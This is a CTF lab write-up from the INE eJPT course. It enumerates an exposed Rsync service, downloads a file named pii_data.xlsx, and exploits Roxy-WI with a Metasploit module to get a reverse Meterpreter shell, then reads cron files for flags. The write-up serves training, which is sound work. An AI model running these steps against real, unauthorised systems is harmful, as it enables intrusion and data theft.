# INE eJPT – Host & Network Penetration Testing

## The Metasploit Framework – CTF 2

**Author:** hero  
**Platform:** INE  
**Certification Path:** eJPT  
**Category:** Host & Network Penetration Testing  
**Module:** The Metasploit Framework  
**Lab:** CTF 2  
**Difficulty:** Practical Lab

---

## Table of Contents

1. Overview
2. Task 1 – Rsync Service Enumeration and Banner Inspection
3. Task 2 – Enumerating and Downloading Rsync Files
4. Task 3 – Exploiting Roxy-WI Using Metasploit
5. Task 4 – Cron Job Enumeration and Flag Discovery
6. Tools Used
7. Key Takeaways
8. Assessment Results

---

## 1. Overview

This lab focused on using network enumeration and the Metasploit Framework to identify exposed services, retrieve information from an Rsync server, exploit a vulnerable web application, and perform post-exploitation enumeration on a Linux target.

The assessment involved two target machines:

- `target1.ine.local` – Rsync server.
- `target2.ine.local` – Web application server running Roxy-WI CMS.

The main objectives were to:

- Identify exposed services and inspect their banners.
- Enumerate accessible Rsync modules and retrieve exposed files.
- Identify the web application running on the second target.
- Exploit Roxy-WI using a Metasploit module.
- Establish a Meterpreter session.
- Enumerate scheduled tasks and investigate cron configuration files to locate the final flag.

---

## 2. Task 1 – Rsync Service Enumeration and Banner Inspection

**Target:** target1.ine.local

### Hint

Enumerate the open ports using Metasploit, and inspect the Rsync banner closely; it might reveal something interesting.

The hint indicated that an Rsync service was exposed on the target. I decided to identify the service and investigate its banner for useful information.

### Understanding Rsync

Rsync is an open-source command-line utility used to copy and synchronize files and directories locally or across a network.

One of its main advantages is that it can transfer only the changed portions of files, reducing bandwidth usage and transfer time.

Rsync can also expose shared directories over a network through its daemon mode. These shared directories are commonly referred to as **modules**.

### Methodology

**Step 1 – Initial Port Scanning**

I started with a fast port scan and service detection:

```bash
nmap -F -T4 -sV target1.ine.local
```

The scan revealed an interesting open port:

- 873 – Rsync

Port 873 is the default TCP port commonly associated with the Rsync daemon.

**Step 2 – Enumerating the Rsync Service**

I connected to the Rsync service and requested the list of available modules:

```bash
rsync rsync://target1.ine.local
```

The service returned information in its banner, including the first flag.

The banner also revealed an interesting module name:

`backupwscohen`

This provided a useful lead for the next enumeration stage.

### Understanding Rsync Module Enumeration

When an Rsync daemon allows module listing, connecting to it without specifying a module can reveal the available shared directories.

Depending on the server configuration, these modules may expose files without requiring authentication.

Inspecting the banner and module information can therefore reveal sensitive information before any exploitation is attempted.

<img width="512" height="220" alt="flag1" src="https://github.com/user-attachments/assets/7fb30d13-ac08-4afe-a3ce-336f5520457a" />

**FLAG 1 – CAPTURED**

---

## 3. Task 2 – Enumerating and Downloading Rsync Files

**Target:** target1.ine.local

### Hint

The files on the Rsync server hold valuable information. Explore the contents to find the flag.

The previous task revealed an accessible Rsync module named `backupwscohen`.

The next objective was to enumerate its contents and retrieve the exposed files.

### Methodology

**Step 1 – Enumerating the Backup Module**

I connected directly to the discovered module:

```bash
rsync rsync://target1.ine.local/backupwscohen
```

The service returned a listing containing three files.

This indicated that the module allowed directory listing and that its contents could potentially be retrieved remotely.

**Step 2 – Downloading the Exposed Files**

I decided to download the contents of the module to my local attacking machine for further inspection.

I used:

```bash
rsync -av rsync://target1.ine.local/backupwscohen ./rsync
```

Understanding the Command

- `rsync` – Executes the file synchronization utility.
- `-a` – Archive mode, preserving file attributes where possible and copying directories recursively.
- `-v` – Verbose mode, displaying the transfer process.
- `rsync://target1.ine.local/backupwscohen` – Remote Rsync module.
- `./rsync` – Local destination directory.

The command successfully retrieved the available files into a local directory named `rsync`.

**Step 3 – Inspecting the Downloaded Files**

I navigated to the downloaded directory:

```bash
cd rsync
```

Then listed its contents:

```bash
ls
```

Among the retrieved files, I identified:

`pii_data.xlsx`

**Step 4 – Retrieving Flag 2**

I inspected the downloaded file:

```bash
cat pii_data.xlsx
```

The file contained the second flag.

This demonstrated how an improperly exposed Rsync module could disclose sensitive files without requiring access to the underlying operating system.

<img width="531" height="133" alt="flag2" src="https://github.com/user-attachments/assets/168fd1b2-378d-4113-8eab-4a85468c130c" />

**FLAG 2 – CAPTURED**

---

## 4. Task 3 – Exploiting Roxy-WI Using Metasploit

**Target:** target2.ine.local

### Hint

Try exploiting the web application to gain a shell using Metasploit.

The hint suggested that the second target hosted a vulnerable web application that could be exploited through the Metasploit Framework.

### Methodology

**Step 1 – Initial Port Scanning**

I started by identifying the exposed services:

```bash
nmap -sV -F -T4 target2.ine.local
```

The scan revealed two open ports:

- 80 – HTTP
- 443 – HTTPS

Since both services were web-related, I decided to investigate the application through a browser.

**Step 2 – Identifying the Web Application**

I opened the target in my browser:

```text
http://target2.ine.local
```

After inspecting the web application, I identified it as:

**Roxy-WI CMS**

This provided the information needed to search for a suitable Metasploit exploitation module.

**Step 3 – Searching for the Roxy-WI Exploitation Module**

I launched Metasploit:

```bash
msfconsole
```

Then searched for available Roxy-WI modules:

```text
search Roxy-wi
```

The search results revealed the following module:

```text
exploit/linux/http/roxy_wi_exec
```

I selected it:

```text
use exploit/linux/http/roxy_wi_exec
```

**Step 4 – Configuring the Exploitation Module**

I configured the remote target:

```text
set RHOSTS target2.ine.local
```

Then configured my local IP address for the reverse connection:

```text
set LHOST <LOCAL_IP>
```

The LHOST value represents the local IP address that the target should connect back to when the reverse payload executes.

**Step 5 – Executing the Exploit**

After configuring the required options, I launched the module:

```text
run
```

The exploit succeeded, and Metasploit established a Meterpreter session.

This provided remote access to the Linux target.

**Step 6 – Retrieving Flag 3**

I navigated to the root directory:

```text
cd /
```

Then listed its contents:

```text
ls
```

I located the flag file and retrieved its contents:

```text
cat flag.txt
```

The third flag was successfully captured.

<img width="578" height="538" alt="flag3" src="https://github.com/user-attachments/assets/d3ef54b5-0a2f-473a-803a-55f9e963700a" />

**FLAG 3 – CAPTURED**

---

## 5. Task 4 – Cron Job Enumeration and Flag Discovery

**Target:** target2.ine.local

### Hint

Automated tasks can sometimes leave clues. Investigate scheduled jobs or running processes to uncover the hidden file.

The hint suggested investigating scheduled tasks on the compromised Linux machine.

Since Linux commonly uses cron to execute scheduled commands and scripts, I decided to inspect the cron configuration directory.

### Understanding Cron

Cron is a time-based job scheduler used in Linux and Unix-like operating systems.

It allows administrators and users to schedule commands or scripts to execute automatically at specific times or intervals.

Cron configuration files can contain useful information during post-exploitation assessments, including:

- Scheduled scripts and commands.
- Script locations and execution paths.
- User accounts associated with scheduled tasks.
- Potentially misconfigured file permissions.

For penetration testers, examining cron jobs can help identify configuration weaknesses and discover sensitive information left behind by automated tasks.

### Methodology

**Step 1 – Opening a Linux Shell**

I switched from the Meterpreter interface to a native Linux shell:

```text
shell
```

Then started an interactive Bash session:

```bash
/bin/bash -i
```

This provided an interactive command-line environment for further Linux enumeration.

**Step 2 – Navigating to the Cron Configuration Directory**

I accessed the directory containing system-wide cron configuration files:

```bash
cd /etc/cron.d
```

**Step 3 – Enumerating Cron Configuration Files**

I listed the directory contents, including hidden entries and file permissions:

```bash
ls -la
```

The output revealed an interesting file:

`www-data-cron`

The filename suggested that it was associated with a scheduled task running under the `www-data` account.

**Step 4 – Inspecting the Cron File**

I examined its contents:

```bash
cat www-data-cron
```

The file contained the final flag.

This completed the post-exploitation enumeration process and the assessment.

<img width="834" height="230" alt="flag4" src="https://github.com/user-attachments/assets/ce67974f-6db5-45b9-b52c-9eeb9e28a8a3" />

**FLAG 4 – CAPTURED**

---

## 6. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service detection |
| Rsync | Enumerating and downloading exposed Rsync modules |
| Linux CLI | Navigating directories and inspecting retrieved files |
| Browser | Identifying the Roxy-WI web application |
| Metasploit Framework | Searching for and executing exploitation modules |
| Meterpreter | Remote access and post-exploitation enumeration |
| Bash | Interactive Linux command execution |
| ls | Enumerating directory contents and file permissions |
| cat | Inspecting files and retrieving flags |

---

## 7. Key Takeaways

1. **Rsync Enumeration:** Learned how to identify an exposed Rsync service and enumerate its available modules.
2. **Banner Inspection:** Practiced inspecting service responses for useful information, including module names and exposed data.
3. **Rsync File Retrieval:** Used Rsync to download files from an accessible remote module for local analysis.
4. **Sensitive Information Exposure:** Understood how improperly configured file-sharing services can expose sensitive information.
5. **Web Application Identification:** Identified Roxy-WI through web application inspection.
6. **Metasploit Module Search:** Practiced searching for and selecting a suitable exploitation module based on the identified application.
7. **Reverse Meterpreter Sessions:** Configured a reverse TCP connection and obtained remote access to a Linux target.
8. **Linux Post-Exploitation:** Used Meterpreter and native Linux commands to inspect the compromised system.
9. **Cron Enumeration:** Investigated `/etc/cron.d` to identify scheduled task configuration files.
10. **Configuration File Inspection:** Learned how scheduled task files can reveal useful information during post-exploitation activities.

---

## 8. Assessment Results

| Task | Target | Technique | Result |
|---|---|---|---|
| Task 1 | target1.ine.local | Rsync Banner Enumeration | Captured |
| Task 2 | target1.ine.local | Rsync Module Enumeration and File Retrieval | Captured |
| Task 3 | target2.ine.local | Roxy-WI Exploitation with Metasploit | Captured |
| Task 4 | target2.ine.local | Linux Cron Enumeration | Captured |

**4 / 4 FLAGS CAPTURED – LAB COMPLETED**

**Author: hero**
